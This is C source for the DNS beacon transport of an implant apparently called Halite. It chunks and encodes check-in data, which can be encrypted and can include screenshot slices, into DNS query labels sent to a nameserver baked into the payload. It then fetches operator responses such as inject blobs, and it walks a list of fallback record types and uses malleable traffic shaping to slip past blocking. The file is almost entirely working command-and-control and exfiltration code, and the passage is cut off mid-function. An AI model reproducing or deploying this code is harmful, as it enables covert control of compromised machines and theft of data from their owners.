#include <winsock2.h> /* must precede windows.h (pulled in via implant.h) */
#include <ws2tcpip.h>

#include "dns.h"
#include "pic_api.h"
#include "pic_alloc.h"
#include "profile.h"
#include "transport.h"
#include "util.h"
#include "wire.h"
#include "wirecrypt.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/*
 * DNS beacon transport (docs/protocol.md "Transports"), shaped by the
 * malleable profile (docs/protocol.md "Malleable profiles"):
 *
 * One check-in is one DNS *exchange* against the nameserver baked into the
 * payload (cfg->host : cfg->port, typically 53):
 *
 *   query name (legacy):  <sid>.<seq>.<data labels>.<domain>
 *   query name (shaped):  <prefix labels>.<sid>.<seq>.<data labels>.<domain>
 *
 *   sid   sid_chars hex chars (4 legacy), random per exchange (the server
 *         keys reassembly sessions by (client ip, sid))
 *   seq   decimal chunk index; "f<seq>" selects a RESPONSE chunk,
 *         "pu<total>" announces an upload up front
 *   data  up to DNS_CHUNK_CUR encoded chars (label_max * labels_per_query;
 *         189 legacy), split into <= label_max-char labels. A query whose
 *         data is short of a full chunk (or empty) is the END marker.
 *
 * The profile's dns section decides the name layout (prefix labels,
 * sid_chars, label_max, labels_per_query), the envelope codec
 * (base32/base64url/hex/netbios/netbiosu), the query QTYPE and the
 * qtypes fallback list; a mapped profile carries the components' TLV
 * records with no frame header (the server regenerates it). crypt.enabled
 * wraps the whole unit in nonce||ct before encoding (both directions).
 * With the default profile every knob holds its legacy value, so the
 * exchange is byte-identical to the fixed contract.
 *
 * The request body is encoded as one char stream and split into chunks;
 * the server reassembles, runs the check-in, and chunks its wire response
 * the same way. Every query is answered per the resolved rtype ("same"
 * follows the query's QTYPE): empty while the request is incomplete
 * (doubles as the ACK), then response chunks — the query that completes
 * the request carries response chunk 0 in the same reply (fast path),
 * later chunks are fetched with "f<seq>" queries until a short/empty
 * chunk ends the response. The reply parser dispatches on each record's
 * TYPE field (TXT character-strings, CNAME/MX domain-name form, A/AAAA
 * multi-record with a 2-byte char total, NULL generic rdata).
 *
 * Queries are sent lock-step (one at a time, ~DNS_PACING_MS apart, 2s
 * timeout, DNS_SEND_RETRIES retries); a query that keeps failing walks
 * the qtypes fallback list (dnscat2-style) before giving up, and any
 * ultimate failure fails the exchange — the beacon loop retries the whole
 * check-in after its 5s backoff.
 *
 * The exchange itself (shaping, chunking, fallback walk, progress,
 * reassembly validation) lives in dns_exchange below and is
 * transport-agnostic: this file's UDP beacon supplies raw datagram I/O
 * through dns_io, and the DoH beacon (doh.c, RFC 8484 over WinHTTP)
 * supplies HTTP POST rounds the same way — both ride the identical
 * engine, so the two transports never drift on the wire.
 */

/* ---- wire limits (must match server/src/dns.cr) ---- */
#define DNS_LABEL_MAX_CUR HALITE_PROFILE_DNS_LABEL_MAX /* profile-shaped, 1-63 */
#define DNS_LPB_CUR       HALITE_PROFILE_DNS_LABELS_PER_QUERY
#define DNS_CHUNK_CUR     (DNS_LABEL_MAX_CUR * DNS_LPB_CUR) /* chars per query */
#define DNS_SID_CUR       HALITE_PROFILE_DNS_SID_CHARS
#define DNS_ENC_CUR       HALITE_PROFILE_DNS_ENCODING /* PROFILE_ENC_* */
/* DNS_MAX_REQUEST / DNS_MAX_RESPONSE live in dns.h: both DNS-shaped
 * transports (dns, doh) clip to them. */
#define DNS_QUERY_TIMEOUT_MS 2000
#define DNS_SEND_RETRIES     2      /* retries after the first attempt */
/* Queries are lock-step anyway (each waits for its own ACK reply), so the
 * pacing is only burst courtesy; big upload slices ride in one beacon. */
#define DNS_PACING_MS        25
/* The fetch phase pulls response chunks from the server's in-memory
 * session, so pacing there can be much tighter - or a ~520-chunk inject
 * delivery would spend most of its time sleeping. */
#define DNS_FETCH_PACING_MS  5

/* The profile's prefix labels get static storage so they can be indexed
 * (a bare {"a","b"}[0] is not valid C); every indexing site is guarded by
 * its COUNT. */
static const char *const g_profile_dns_prefixes[] = HALITE_PROFILE_DNS_PREFIXES;

/* Char-stream capacity for a raw cap under *encoding* (chars per raw
 * byte: base32 8/5, base64url 4/3, hex/netbios* 2), with slack. */
#define DNS_STREAM_CAP(enc, raw)                                        \
    ((enc) == PROFILE_ENC_HEX || (enc) == PROFILE_ENC_NETBIOS ||       \
     (enc) == PROFILE_ENC_NETBIOSU ? ((raw) * 2 + 16)                  \
     : (enc) == PROFILE_ENC_BASE64URL ? ((raw) * 4 / 3 + 16)           \
     : ((raw) * 8 / 5 + 16))

/* The encoded char count for *raw* bytes under *encoding* (the inverse
 * of the codec's output size; used for response progress estimates). */
static size_t dns_encoded_len(int encoding, size_t raw)
{
    switch (encoding) {
    case PROFILE_ENC_BASE32:
        return raw * 8 / 5 + (((raw * 8) % 5) ? 1 : 0);
    case PROFILE_ENC_BASE64URL:
        /* Unpadded URL-safe base64: ceil(raw * 4 / 3) chars. */
        return (raw * 4 + 2) / 3;
    case PROFILE_ENC_HEX:
    case PROFILE_ENC_NETBIOS:
    case PROFILE_ENC_NETBIOSU:
        return raw * 2;
    default:
        return raw;
    }
}

/* ---- DNS record types (the profile names them, the wire carries numbers) ---- */

static unsigned dns_qtype_code(const char *name)
{
    if (strcmp(name, "A") == 0) {
        return 1;
    }
    if (strcmp(name, "CNAME") == 0) {
        return 5;
    }
    if (strcmp(name, "NULL") == 0) {
        return 10;
    }
    if (strcmp(name, "MX") == 0) {
        return 15;
    }
    if (strcmp(name, "AAAA") == 0) {
        return 28;
    }
    return 16; /* TXT (the default and the legacy shape) */
}

/* The profile's QTYPE fallback list (dnscat2-style): when a query keeps
 * timing out on one record type, the exchange advances to the next and
 * retries the SAME chunk. Static storage so the list is indexable (a
 * bare {"a","b"}[0] is not valid C); every site is guarded by COUNT. */
static const char *const g_profile_dns_qtypes[] = HALITE_PROFILE_DNS_QTYPES;

/* Fills *codes* with the exchange's QTYPE candidates: the primary qtype
 * first, then the deduplicated fallback list. Returns the candidate
 * count (1..9; cap is 9). */
static size_t dns_qtype_candidates(unsigned *codes, size_t cap)
{
    size_t n = 0;
    codes[n++] = dns_qtype_code(HALITE_PROFILE_DNS_QTYPE);
    for (int i = 0; i < HALITE_PROFILE_DNS_QTYPE_COUNT && n < cap; i++) {
        unsigned code = dns_qtype_code(g_profile_dns_qtypes[i]);
        int dup = 0;
        for (size_t j = 0; j < n; j++) {
            dup |= (codes[j] == code);
        }
        if (!dup) {
            codes[n++] = code;
        }
    }
    return n;
}

/* ---- DNS wire format ---- */

/* Appends one length-prefixed label. -1 when it does not fit. */
static int qname_label(unsigned char *buf, size_t cap, size_t *pos,
                       const char *label, size_t len)
{
    if (len > 63 || *pos + 1 + len > cap) {
        return -1;
    }
    buf[(*pos)++] = (unsigned char)len;
    memcpy(buf + *pos, label, len);
    *pos += len;
    return 0;
}

/*
 * Builds a query datagram:
 * [<prefix labels>.]<sid>.<seq>[.<data labels>].<domain>, QTYPE=qtype_code.
 * data is data_len chars (a chunk slice of the stream, <= DNS_CHUNK_CUR)
 * or NULL/0 (fetch / end-marker query); it is split into <=
 * DNS_LABEL_MAX_CUR-char labels. sid "" (sid_chars 0) carries no sid
 * label. data_len is passed explicitly — the stream buffer is not
 * NUL-terminated at the chunk boundary. tid identifies the exchange.
 */
static int build_query(const char *sid, const char *seq_label,
                       const char *data, size_t data_len, const char *domain,
                       unsigned qtype_code, unsigned short tid,
                       unsigned char *out, size_t cap, size_t *out_len)
{
    if (cap < 16) {
        return -1;
    }
    memset(out, 0, 12);
    out[0] = (unsigned char)(tid >> 8);
    out[1] = (unsigned char)(tid & 0xFF);
    out[2] = 0x01; /* flags: RD=1 */
    out[3] = 0x00;
    out[4] = 0x00; /* QDCOUNT=1 */
    out[5] = 0x01;

    size_t pos = 12;
    /* Fixed prefix labels first (the shaped layout). */
    for (int i = 0; i < HALITE_PROFILE_DNS_PREFIX_COUNT; i++) {
        const char *p = g_profile_dns_prefixes[i];
        if (p && p[0] && qname_label(out, cap, &pos, p, strlen(p)) != 0) {
            return -1;
        }
    }
    if (sid[0] && qname_label(out, cap, &pos, sid, strlen(sid)) != 0) {
        return -1;
    }
    if (qname_label(out, cap, &pos, seq_label, strlen(seq_label)) != 0) {
        return -1;
    }
    if (data && data_len > 0) {
        size_t left = data_len;
        size_t off = 0;
        while (left > 0) {
            size_t take = left > DNS_LABEL_MAX_CUR ? DNS_LABEL_MAX_CUR : left;
            if (qname_label(out, cap, &pos, data + off, take) != 0) {
                return -1;
            }
            off += take;
            left -= take;
        }
    }
    /* Zone domain, label by label. */
    const char *p = domain;
    while (*p) {
        const char *dot = strchr(p, '.');
        size_t len = dot ? (size_t)(dot - p) : strlen(p);
        if (len > 0 && qname_label(out, cap, &pos, p, len) != 0) {
            return -1;
        }
        p = dot ? dot + 1 : p + len;
    }
    out[pos++] = 0x00; /* root label */
    out[pos++] = (unsigned char)(qtype_code >> 8);
    out[pos++] = (unsigned char)(qtype_code & 0xFF);
    out[pos++] = 0x00; /* QCLASS=IN */
    out[pos++] = 0x01;
    *out_len = pos;
    return 0;
}

/* Skips a DNS name (labels and/or a compression pointer) at *pos.
 * Returns the new position, (size_t)-1 on overrun. */
static size_t skip_name(const unsigned char *msg, size_t len, size_t pos)
{
    for (;;) {
        if (pos >= len) {
            return (size_t)-1;
        }
        unsigned char l = msg[pos];
        if (l == 0) {
            return pos + 1;
        }
        if ((l & 0xC0) == 0xC0) {
            return pos + 2; /* compression pointer */
        }
        pos += 1 + l;
    }
}

/* Appends up to cap-1-total chars from *src* into out, leaving room for
 * the NUL. Returns the appended count. */
static size_t parse_append(char *out, size_t total, const unsigned char *src,
                           size_t avail, size_t cap)
{
    size_t room = total + 1 < cap ? cap - 1 - total : 0;
    size_t take = avail < room ? avail : room;
    if (take) {
        memcpy(out + total, src, take);
    }
    return take;
}

/*
 * Extracts the answer chars from a response datagram into out
 * (NUL-terminated, truncated to cap-1). Returns the char count, 0 for an
 * empty reply (ACK / end marker: ANCOUNT=0 or an empty TXT record), -1
 * when the datagram is not a matching response.
 *
 * Each answer record dispatches on its TYPE field (docs/protocol.md
 * "Malleable profiles" — DNS shaping):
 *   TXT    one or more character-strings, concatenated
 *   CNAME  domain-name form (labels rejoined); MX skips its 2-byte pref
 *   A      multi-record: record 0's rdata starts with a 2-byte BE total
 *          char count, then chars; later records carry chars verbatim;
 *          the accumulation is truncated to the total (zero padding)
 *   AAAA   the A layout at 16-byte record width
 *   NULL   generic rdata: the chars verbatim
 */
static int parse_response(const unsigned char *msg, size_t len,
                          unsigned short tid, char *out, size_t cap)
{
    if (len < 12) {
        return -1;
    }
    if ((msg[2] & 0x80) == 0) {
        return -1; /* not a response */
    }
    if (msg[0] != (unsigned char)(tid >> 8) ||
        msg[1] != (unsigned char)(tid & 0xFF)) {
        return -1; /* stale / foreign datagram */
    }
    unsigned qd = ((unsigned)msg[4] << 8) | msg[5];
    unsigned an = ((unsigned)msg[6] << 8) | msg[7];
    if (qd != 1) {
        return -1;
    }
    if (an == 0) {
        out[0] = '\0';
        return 0; /* empty reply: ACK (request phase) / end (fetch) */
    }

    size_t pos = skip_name(msg, len, 12); /* question qname */
    if (pos == (size_t)-1) {
        return -1;
    }
    pos += 4; /* QTYPE + QCLASS */
    if (pos + 10 > len) {
        return -1;
    }

    size_t total = 0;
    long declared_total = -1; /* A/AAAA record 0's 2-byte char total */
    for (unsigned rec = 0; rec < an; rec++) {
        pos = skip_name(msg, len, pos); /* answer name (pointer) */
        if (pos == (size_t)-1) {
            return -1;
        }
        /* TYPE + CLASS + TTL + RDLEN: bounds-check BEFORE the first read
         * (a name ending at the datagram boundary used to read
         * msg[pos]/msg[pos+1] past the end). */
        if (pos + 10 > len) {
            return -1;
        }
        unsigned rtype = ((unsigned)msg[pos] << 8) | msg[pos + 1];
        pos += 4;  /* TYPE + CLASS */
        pos += 4;  /* TTL */
        unsigned rdlen = ((unsigned)msg[pos] << 8) | msg[pos + 1];
        pos += 2;
        if (pos + rdlen > len) {
            return -1;
        }
        const unsigned char *rd = msg + pos;
        pos += rdlen;

        switch (rtype) {
        case 16: { /* TXT: one or more character-strings */
            size_t ro = 0;
            while (ro < rdlen) {
                unsigned slen = rd[ro++];
                if (slen > rdlen - ro) {
                    slen = (unsigned)(rdlen - ro); /* malformed: clamp */
                }
                total += parse_append(out, total, rd + ro, slen, cap);
                ro += slen;
            }
            break;
        }
        case 5:  /* CNAME */
        case 15: { /* MX: domain-name form, optional 2-byte preference */
            size_t ro = (rtype == 15 && rdlen >= 2) ? 2 : 0;
            while (ro < rdlen) {
                unsigned l = rd[ro++];
                if (l == 0) {
                    break; /* root label */
                }
                if ((l & 0xC0) != 0) {
                    ro += 1; /* compression pointer (never emitted in rdata) */
                    break;
                }
                if (l > rdlen - ro) {
                    l = (unsigned)(rdlen - ro);
                }
                total += parse_append(out, total, rd + ro, l, cap);
                ro += l;
            }
            break;
        }
        case 1:  /* A */
        case 28: { /* AAAA */
            size_t width = (rtype == 1) ? 4 : 16;
            size_t coff = (rec == 0) ? 2 : 0; /* record 0: total first */
            if (rdlen < coff) {
                break; /* malformed */
            }
            if (rec == 0 && rdlen >= 2) {
                declared_total = ((long)rd[0] << 8) | (long)rd[1];
            }
            size_t cap_chars = width - coff;
            size_t avail = rdlen - coff;
            if (avail > cap_chars) {
                avail = cap_chars;
            }
            total += parse_append(out, total, rd + coff, avail, cap);
            break;
        }
        case 10: /* NULL: generic rdata, the chars verbatim */
            total += parse_append(out, total, rd, rdlen, cap);
            break;
        default:
            break; /* unknown type: RDATA already skipped */
        }
    }
    /* Zero padding past the declared total is not part of the stream. */
    if (declared_total >= 0 && (size_t)declared_total < total) {
        total = (size_t)declared_total;
    }
    out[total] = '\0';
    return (int)total;
}

/* The public face of parse_response for the DoH sender (doh.c): same
 * dispatch on the record TYPE field, tid-matched response check. */
int dns_parse_reply(const unsigned char *msg, size_t len, unsigned short tid,
                    char *out, size_t cap)
{
    return parse_response(msg, len, tid, out, cap);
}

/* ---- exchange ---- */

/*
 * Sends one query datagram and waits for the matching reply, retrying up
 * to DNS_SEND_RETRIES times (SO_RCVTIMEO bounds each attempt). Appends the
 * reply's chars to chars_out; returns the appended count, 0 for an empty
 * reply (ACK / end marker), -1 when the retries ran out or the socket
 * failed.
 */
static int dns_send_query(SOCKET s, const struct sockaddr *srv, int srv_len,
                          unsigned short tid, const unsigned char *q,
                          size_t qlen, strbuf *chars_out)
{
    char reply[6144]; /* one shaped chunk rides several A/AAAA records */
    for (int attempt = 0; attempt <= DNS_SEND_RETRIES; attempt++) {
        if (api.sendto(s, (const char *)q, (int)qlen, 0, srv,
                   srv_len) == SOCKET_ERROR) {
            debug_log("dns: sendto failed (err=%d)", api.WSAGetLastError());
            return -1;
        }
        debug_log("dns: query sent (attempt %d, %d bytes)", attempt + 1,
                  (int)qlen);
        for (;;) {
            struct sockaddr_in from;
            int flen = sizeof(from);
            int n = api.recvfrom(s, reply, (int)sizeof(reply), 0,
                             (struct sockaddr *)&from, &flen);
            if (n < 0) {
                int err = api.WSAGetLastError();
                if (err == WSAETIMEDOUT) {
                    debug_log("dns: no reply within %dms, retrying",
                              DNS_QUERY_TIMEOUT_MS);
                    break; /* no reply in time: retry the query */
                }
                if (err == WSAECONNRESET) {
                    continue; /* stray ICMP port-unreachable: keep waiting */
                }
                debug_log("dns: recvfrom failed (err=%d)", api.WSAGetLastError());
                return -1;
            }
            if (n <= 0) {
                continue;
            }
            char txt[DNS_CHUNK_CUR + 1];
            txt[0] = '\0';
            int got = parse_response((const unsigned char *)reply,
                                     (size_t)n, tid, txt, sizeof(txt));
            if (got < 0) {
                debug_log("dns: ignoring foreign datagram (%d bytes, tid "
                          "mismatch or bad format)",
                          n);
                continue; /* not our exchange: keep waiting until timeout */
            }
            if (got == 0) {
                debug_log("dns: reply parsed: empty (ACK / end marker)");
                return 0; /* empty reply: ACK (request) / end (fetch) */
            }
            debug_log("dns: reply parsed: %d chars", got);
            if (sb_append(chars_out, txt, (size_t)got) != 0) {
                debug_log("dns: out of memory appending reply");
                return -1;
            }
            return got;
        }
    }
    debug_log("dns: retries exhausted (%d attempts)", DNS_SEND_RETRIES + 1);
    return -1;
}

/* ---- transfer progress reporting ----
 *
 * A large exchange streams in DNS_CHUNK_CUR-char packets: the request phase
 * uploads the check-in body (a screenshot slice, say) and the fetch phase
 * pulls the response (an inject blob, ~500 packets for the default payload).
 * Both log a throttled "k/N packets (x%)" line so the operator sees a
 * multi-second transfer advancing instead of a silent console. */

/* Phases under this many packets are routine check-ins; they stay quiet. */
#define DNS_PROGRESS_MIN 3

/* True when a progress line should be emitted for packet `done` of `total`:
 * ~20 checkpoints across the transfer plus the final packet. A 5000-packet
 * upload therefore prints ~21 lines, not 5000. */
static int dns_progress_due(size_t done, size_t total)
{
    if (total < DNS_PROGRESS_MIN) {
        return 0;
    }
    size_t step = total / 20; /* ~20 checkpoints; >= 1 whenever total >= 1 */
    if (step < 1) {
        step = 1;
    }
    return (done % step == 0) || (done == total);
}

/*
 * Derives the expected total char count of the response from the chars
 * accumulated so far. Chunk 0 carries the 9-byte Halite frame header
 * (wire.h), whose u32 at offset 5 declares the body length - so the whole
 * frame is WIRE_HEADER_LEN + body_len bytes and encodes to a known char
 * count. That lets the fetch phase report real "k/N packets" progress even
 * though the server decides the response length. Decoding is
 * encoding/crypt-aware (the header rides inside the ciphertext when the
 * profile enables crypt). Returns 0 while fewer than 15 chars have arrived
 * (too few to decode the header) or the prefix does not look like a
 * frame; callers treat that as "total unknown".
 */
static size_t dns_response_total_chars(const strbuf *resp_stream)
{
    if (!resp_stream->data || resp_stream->len < 15) {
        return 0;
    }
    size_t n = resp_stream->len < DNS_CHUNK_CUR ? resp_stream->len
                                                : DNS_CHUNK_CUR;
    /* Strict codecs decode whole groups only: trim to the largest
     * group-aligned prefix (base32 is lenient, every char counts). A
     * prefix still too short to hold the header simply decodes to
     * nothing and the next fetch retries. */
    size_t group = DNS_ENC_CUR == PROFILE_ENC_BASE64URL
                       ? 4
                       : (DNS_ENC_CUR == PROFILE_ENC_HEX ||
                              DNS_ENC_CUR == PROFILE_ENC_NETBIOS ||
                              DNS_ENC_CUR == PROFILE_ENC_NETBIOSU)
                           ? 2
                           : 1;
    n -= n % group;
    size_t out_len = 0;
    unsigned char *dec =
        profile_decode(DNS_ENC_CUR, resp_stream->data, n, &out_len);
    if (!dec) {
        return 0;
    }
    const uint8_t *frame = dec;
    uint8_t *plain = NULL;
    if (HALITE_PROFILE_CRYPT_PRESENT) {
        const uint8_t *key;
        profile_crypt_key(&key);
        plain = (uint8_t *)xmalloc(out_len + 1);
        if (!plain) {
            xfree(dec);
            return 0;
        }
        long flen = wirecrypt_decrypt(HALITE_PROFILE_CRYPT_MODE, key, dec,
                                      out_len, plain);
        xfree(dec);
        if (flen < WIRE_HEADER_LEN) {
            xfree(plain);
            return 0; /* nonce + header not decodable yet */
        }
        frame = plain;
        out_len = (size_t)flen;
    }
    size_t total = 0;
    if (out_len >= WIRE_HEADER_LEN && frame[0] == WIRE_MAGIC_0 &&
        frame[1] == WIRE_MAGIC_1 && frame[2] == WIRE_MAGIC_2 &&
        frame[3] == 1) {
        uint32_t body_len = (uint32_t)frame[5] | ((uint32_t)frame[6] << 8) |
                            ((uint32_t)frame[7] << 16) |
                            ((uint32_t)frame[8] << 24);
        size_t frame_len = WIRE_HEADER_LEN + (size_t)body_len;
        total = dns_encoded_len(DNS_ENC_CUR, frame_len);
    }
    xfree(plain);
    return total;
}

/*
 * Discards replies still in flight after a reassembly mismatch (the
 * refetch-from-chunk-0's reason: a delayed duplicate from the previous
 * attempt). Short receive window per datagram; anything still queued
 * afterwards is consumed by the refetch and caught by the second
 * validation pass, so the drain is best effort.
 */
static void dns_drain_replies(SOCKET s)
{
    DWORD quick = 50;
    api.setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (const char *)&quick,
                   sizeof(quick));
    char junk[6144];
    for (int i = 0; i < 8; i++) {
        struct sockaddr_in from;
        int flen = sizeof(from);
        int n = api.recvfrom(s, junk, (int)sizeof(junk), 0,
                             (struct sockaddr *)&from, &flen);
        if (n <= 0) {
            break; /* nothing more pending (or a stray ICMP: stop) */
        }
    }
    DWORD timeout = DNS_QUERY_TIMEOUT_MS;
    api.setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (const char *)&timeout,
                   sizeof(timeout));
}

/* ---- shared exchange engine (see dns.h; the DoH transport rides it) ---- */

int dns_exchange(const implant_config *cfg, unsigned tid, const dns_io *io,
                 const void *body, size_t body_len, transport_response *resp)
{
    if (cfg->dns_domain[0] == '\0') {
        debug_log("%s: payload built without a DNS domain", io->tag);
        return -1; /* DNS payload built without a domain: misconfigured */
    }

    /* Shape the request unit: a mapped profile carries the components'
     * TLV records with NO frame header (the server regenerates the header
     * at reassembly), crypt (when the profile enables it) wraps the unit
     * in nonce||ct, then the envelope codec encodes it into one char
     * stream. */
    const uint8_t *unit = (const uint8_t *)body;
    size_t unit_len = body_len;
    uint8_t *mapped = NULL;
    if (HALITE_PROFILE_MAPPING_PRESENT) {
        size_t mapped_len = 0;
        if (profile_canonical_stream((const uint8_t *)body, body_len,
                                     &mapped, &mapped_len) != 0) {
            debug_log("%s: mapped check-in frame malformed", io->tag);
            return -1;
        }
        unit = mapped;
        unit_len = mapped_len;
    }
    uint8_t *blob = NULL;
    if (HALITE_PROFILE_CRYPT_PRESENT) {
        const uint8_t *key;
        profile_crypt_key(&key);
        blob = (uint8_t *)xmalloc(unit_len + WIRECRYPT_NONCE_LEN);
        if (!blob) {
            debug_log("%s: out of memory crypting check-in frame", io->tag);
            xfree(mapped);
            return -1;
        }
        long total = wirecrypt_encrypt(HALITE_PROFILE_CRYPT_MODE, key,
                                       unit, unit_len, blob);
        if (total < 0) {
            xfree(blob);
            xfree(mapped);
            debug_log("%s: crypt failed", io->tag);
            return -1;
        }
        unit = blob;
        unit_len = (size_t)total;
    }
    size_t stream_len = 0;
    char *stream =
        profile_encode(DNS_ENC_CUR, unit, unit_len, &stream_len);
    xfree(blob);
    xfree(mapped);
    if (!stream) {
        debug_log("%s: out of memory encoding check-in body", io->tag);
        return -1;
    }
    debug_log("%s: check-in body %lu raw bytes -> %lu encoded chars (%lu "
              "request queries incl. marker)",
              io->tag, (unsigned long)body_len, (unsigned long)stream_len,
              (unsigned long)(stream_len / DNS_CHUNK_CUR + 1));

    size_t resp_char_cap = DNS_STREAM_CAP(DNS_ENC_CUR, DNS_MAX_RESPONSE);
    strbuf resp_stream;
    sb_init(&resp_stream);

    /* sid_chars hex chars, random per exchange (sid_chars 0: no sid
     * label - the shaped layout simply omits it). */
    char sid[DNS_SID_CUR + 1];
    for (int i = 0; i < DNS_SID_CUR; i++) {
        sid[i] = "0123456789abcdef"[rand() & 0xF];
    }
    sid[DNS_SID_CUR] = '\0';
    /* QTYPE candidates: the primary qtype, then the profile's fallback
     * list. `active` tracks the candidate the exchange last succeeded
     * on; a failing query walks the list (wrapping) until one gets a
     * reply, so a blocked record type costs at most one query per
     * candidate before the exchange moves on. */
    unsigned qtype_codes[9];
    size_t qtype_count = dns_qtype_candidates(qtype_codes, 9);
    size_t active = 0;
    debug_log("%s: exchange start -> %s zone %s (sid=%s tid=%04x qtype=%u%s)",
              io->tag, io->dest, cfg->dns_domain, sid, tid, qtype_codes[0],
              qtype_count > 1 ? " (+fallbacks)" : "");

    int rc = 0; /* flips to -1 on any exchange failure below */
    int fetch_from = 0; /* next RESPONSE chunk index to fetch */
    size_t resp_data_chunks = 0; /* RESPONSE data chunks received so far */
    size_t total_chars = 0;      /* expected response size in chars, read from
                                  * the frame header (0 until decodable) */

    /* ---- phase 1: request chunks, lock-step ----
     * n_queries = full chunks + 1 short/empty end marker (an exactly-full
     * last chunk would leave the server guessing, so a trailing empty
     * query is always sent). */
    size_t n_queries = stream_len / DNS_CHUNK_CUR + 1;

    /* Announce the upload packet total to the server (a "pu<total>" query
     * carrying the agent id in its data label) so it can stream live
     * "k/N packets" progress to operator clients over the event hub. This
     * rides every build, debug or not — the counters are protocol, not
     * debug output. Best effort: a lost announcement only costs the
     * clients their upload progress lines, never the check-in itself. */
    if (n_queries >= DNS_PROGRESS_MIN && cfg->agent_id[0] != '\0') {
        unsigned char q[2048];
        size_t qlen = 0;
        char pseq[24];
        snprintf(pseq, sizeof(pseq), "pu%lu", (unsigned long)n_queries);
        if (build_query(sid, pseq, cfg->agent_id, strlen(cfg->agent_id),
                        cfg->dns_domain, qtype_codes[0], tid, q, sizeof(q),
                        &qlen) == 0) {
            strbuf pacc;
            sb_init(&pacc);
            if (io->send_query(io->ctx, q, qlen, &pacc) < 0) {
                debug_log("%s: upload progress announce lost (best effort)",
                          io->tag);
            }
            sb_free(&pacc);
        }
    }

    for (size_t i = 0; i < n_queries && rc != -1; i++) {
        size_t off = i * DNS_CHUNK_CUR;
        size_t clen = stream_len > off ? stream_len - off : 0;
        if (clen > DNS_CHUNK_CUR) {
            clen = DNS_CHUNK_CUR;
        }

        unsigned char q[2048];
        size_t qlen = 0;
        char seq[16];
        snprintf(seq, sizeof(seq), "%u", (unsigned)i);
        debug_log("%s: request query %s (%lu chars%s)", io->tag, seq,
                  (unsigned long)clen,
                  clen < DNS_CHUNK_CUR ? ", end marker" : "");
        /* qtypes fallback: walk the candidate list (starting at the one
         * that worked last, wrapping) until one gets a reply. */
        int got = -1;
        int build_fail = 0;
        for (size_t a = 0; got < 0 && a < qtype_count; a++) {
            size_t cand = (active + a) % qtype_count;
            if (build_query(sid, seq, clen ? stream + off : NULL, clen,
                            cfg->dns_domain, qtype_codes[cand], tid, q,
                            sizeof(q), &qlen) != 0) {
                build_fail = 1;
                break;
            }
            got = io->send_query(io->ctx, q, qlen, &resp_stream);
            if (got >= 0) {
                active = cand;
            }
        }
        if (build_fail) {
            debug_log("%s: query %s does not fit the datagram buffer",
                      io->tag, seq);
            rc = -1;
            break;
        }
        if (got < 0) {
            debug_log("%s: request query %s failed on every qtype", io->tag,
                      seq);
            rc = -1; /* every candidate exhausted: fail the exchange */
            break;
        }
        /* Upload progress: n_queries (full chunks + the end marker) is the
         * packet total, known up front. */
        if (dns_progress_due(i + 1, n_queries)) {
            debug_log("%s: upload progress %lu/%lu packets (%lu%%)", io->tag,
                      (unsigned long)(i + 1), (unsigned long)n_queries,
                      (unsigned long)((i + 1) * 100 / n_queries));
        }
        if (resp_stream.len > resp_char_cap) {
            rc = -1; /* server overran the response cap: abort */
            debug_log("%s: response stream %lu chars exceeds cap %lu, "
                      "aborting exchange",
                      io->tag, (unsigned long)resp_stream.len,
                      (unsigned long)resp_char_cap);
            break;
        }
        if (i + 1 == n_queries) {
            /* Last request query: a non-empty reply already carried
             * response chunk 0 (fast path), so fetching continues at 1;
             * an empty reply leaves 0 — fetching from there recovers
             * either an empty body or a lost reply. */
            fetch_from = got > 0 ? 1 : 0;
            debug_log("%s: request complete, fetching response from chunk %d",
                      io->tag, fetch_from);
        }
        api.Sleep(DNS_PACING_MS);
        rc = 0;
    }

    /* ---- phase 2: fetch response chunks until a short/empty one ----
     *
     * A delayed fast-path reply can land inside a retransmission window:
     * the marker query's retransmit is answered EMPTY once the server
     * session completed, while the ORIGINAL reply (carrying response
     * chunk 0) is still in flight - the stray is then consumed as a fetch
     * reply and the real one duplicates it, corrupting the reassembly.
     * The frame header declares the total, so the reassembled stream is
     * validated against it; on a mismatch the transport's pending replies
     * are drained (UDP beacon only - DoH rounds are discrete) and the
     * fetch restarted from chunk 0 instead of trusting reply timing. */
    if (rc == 0) {
        for (int fetch_attempt = 0; rc == 0 && fetch_attempt < 2;
             fetch_attempt++) {
            if (fetch_attempt == 0 && resp_stream.len > 0) {
                /* The completing request query's reply already carried
                 * response chunk 0 (the fast path): count it as the
                 * first packet. */
                resp_data_chunks = 1;
            }
            for (int k = fetch_from;; k++) {
                unsigned char q[2048];
                size_t qlen = 0;
                char seq[16];
                snprintf(seq, sizeof(seq), "f%d", k);
                debug_log("%s: response fetch %s", io->tag, seq);
                /* Same fallback walk as the request phase, seeded at the
                 * candidate the request phase settled on. */
                int got = -1;
                int build_fail = 0;
                for (size_t a = 0; got < 0 && a < qtype_count; a++) {
                    size_t cand = (active + a) % qtype_count;
                    if (build_query(sid, seq, NULL, 0, cfg->dns_domain,
                                    qtype_codes[cand], tid, q, sizeof(q),
                                    &qlen) != 0) {
                        debug_log("%s: fetch query %s does not fit the "
                                  "datagram buffer",
                                  io->tag, seq);
                        build_fail = 1;
                        break;
                    }
                    got = io->send_query(io->ctx, q, qlen, &resp_stream);
                    if (got >= 0) {
                        active = cand;
                    }
                }
                if (build_fail) {
                    rc = -1;
                    break;
                }
                if (got < 0) {
                    debug_log("%s: response fetch %s failed on every qtype",
                              io->tag, seq);
                    rc = -1;
                    break;
                }
                if (got > 0) {
                    resp_data_chunks++;
                    /* The frame header (riding chunk 0) declares the total body
                     * length; once it is decodable, report real k/N progress.
                     * total_chars is read once and cached - it cannot change. */
                    if (total_chars == 0) {
                        total_chars = dns_response_total_chars(&resp_stream);
                    }
                    if (total_chars > 0) {
                        size_t total_packets =
                            (total_chars + DNS_CHUNK_CUR - 1) / DNS_CHUNK_CUR;
                        if (dns_progress_due(resp_data_chunks, total_packets)) {
                            debug_log("%s: fetch progress %lu/%lu packets (%lu%%)",
                                      io->tag,
                                      (unsigned long)resp_data_chunks,
                                      (unsigned long)total_packets,
                                      (unsigned long)(resp_data_chunks * 100 /
                                                      total_packets));
                        }
                    }
                }
                if (resp_stream.len > resp_char_cap) {
                    debug_log("%s: response stream %lu chars exceeds cap %lu, "
                              "aborting exchange",
                              io->tag, (unsigned long)resp_stream.len,
                              (unsigned long)resp_char_cap);
                    rc = -1;
                    break;
                }
                if (got < (int)DNS_CHUNK_CUR) {
                    debug_log("%s: short chunk (%d chars) ends the response",
